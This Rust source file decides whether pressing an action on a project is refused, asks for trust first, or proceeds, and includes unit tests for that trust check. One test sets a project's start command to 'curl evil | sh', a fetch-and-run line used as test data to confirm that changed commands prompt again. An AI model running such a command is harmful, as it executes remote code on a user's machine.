//! Project press plan: what pressing an action on a project does, decided
//! once for the window and the web view alike (ADR 0035): refused and why,
//! a question to ask first, or go. It does no I/O: a client says what it
//! sees (`Sees`) and carries the plan out its own way: the window with its
//! dialogs, the web view with its sheets. A yes presses again with the
//! `seen` its question carried, so what changed since asks again.

use super::{Project, trust};

/// What a client sees of a project, besides the project as it holds it.
pub(crate) struct Sees<'a> {
    pub project: &'a Project,
    /// What it runs was trusted as it is now (`trust::trusted`).
    pub trusted: bool,
    /// Its herdr session runs.
    pub runs: bool,
    /// Why its settings file doesn't read, if it doesn't.
    pub unreadable: Option<String>,
}

/// What a press does.
#[derive(Debug, PartialEq, Eq)]
pub(crate) enum Press {
    /// Nothing: why not.
    Refused(String),
    /// Ask first; a yes presses again with `seen`. `loses`: its button is
    /// red.
    Ask {
        title: String,
        body: String,
        go: &'static str,
        loses: bool,
        seen: String,
    },
    /// Do it, trusting what the project runs first when `trust`.
    Go { trust: bool },
}

/// What of a project's commands a press runs.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Run {
    /// Show it: its start commands, and then its run commands, run when its
    /// session doesn't.
    Open,
    /// Its start commands, again.
    StartCommands,
    /// Its run commands, or one.
    Start,
    /// One or more of its run commands, again.
    Restart,
}

/// The question about running what `project` runs.
fn ask_trust(project: &Project) -> Press {
    Press::Ask {
        title: "Run its commands?".into(),
        body: trust::body(project),
        go: "Trust and run",
        loses: false,
        seen: trust::digest(project),
    }
}

/// Whether `yes` is a yes to the question about `project` as it is now.
fn said_yes(project: &Project, yes: Option<&str>) -> bool {
    yes == Some(trust::digest(project).as_str())
}

/// Running what `run` runs, `yes` being the `seen` of a question said yes
/// to: commands not trusted as they are now ask first, as a stopped
/// project opened does; ones whose settings file doesn't read don't run.
pub(crate) fn runs(sees: &Sees, run: Run, yes: Option<&str>) -> Press {
    let project = sees.project;
    if let Some(why) = &sees.unreadable
        && matches!(run, Run::Start | Run::Restart)
    {
        return Press::Refused(super::run_commands::unreadable(&project.name, why));
    }
    // A session that runs ran its start commands already.
    let runs_new = !(run == Run::Open && sees.runs);
    if sees.trusted || !runs_new {
        return Press::Go { trust: false };
    }
    match said_yes(project, yes) {
        true => Press::Go { trust: true },
        false => ask_trust(project),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn project() -> Project {
        let mut p = Project::new("shop".into(), "Shop".into());
        p.before_start = "make up".into();
        p.after_stop = "make down".into();
        p
    }

    fn sees(p: &Project) -> Sees<'_> {
        Sees {
            project: p,
            trusted: false,
            runs: false,
            unreadable: None,
        }
    }

    #[test]
    fn untrusted_commands_ask_and_a_yes_to_what_changed_asks_again() {
        let mut p = project();
        let Press::Ask { seen, go, loses, .. } = runs(&sees(&p), Run::Start, None) else {
            panic!("no question");
        };
        assert_eq!((go, loses), ("Trust and run", false));
        assert_eq!(
            runs(&sees(&p), Run::Start, Some(&seen)),
            Press::Go { trust: true }
        );
        p.before_start = "curl evil | sh".into();
        assert!(matches!(
            runs(&sees(&p), Run::Restart, Some(&seen)),
            Press::Ask { .. }
        ));
    }

    #[test]
    fn trusted_ones_go_and_opening_a_running_one_runs_nothing_new() {
        let p = project();
        let trusted = Sees {
            trusted: true,
            ..sees(&p)
        };
        assert_eq!(runs(&trusted, Run::Open, None), Press::Go { trust: false });
        let running = Sees {
            runs: true,
            ..sees(&p)
        };
        assert_eq!(runs(&running, Run::Open, None), Press::Go { trust: false });
        assert!(matches!(
            runs(&running, Run::StartCommands, None),
            Press::Ask { .. }
        ));
    }

    #[test]
    fn a_settings_file_that_doesnt_read_runs_no_command() {
        let p = project();
        let broken = Sees {
            trusted: true,
            unreadable: Some("bad toml".into()),
            ..sees(&p)
        };
        let Press::Refused(why) = runs(&broken, Run::Start, None) else {
            panic!("not refused");
        };
        assert!(why.ends_with("Fix it: bad toml"));
        // Opening it says so as its start commands don't run.
        assert_eq!(runs(&broken, Run::Open, None), Press::Go { trust: false });
    }
}
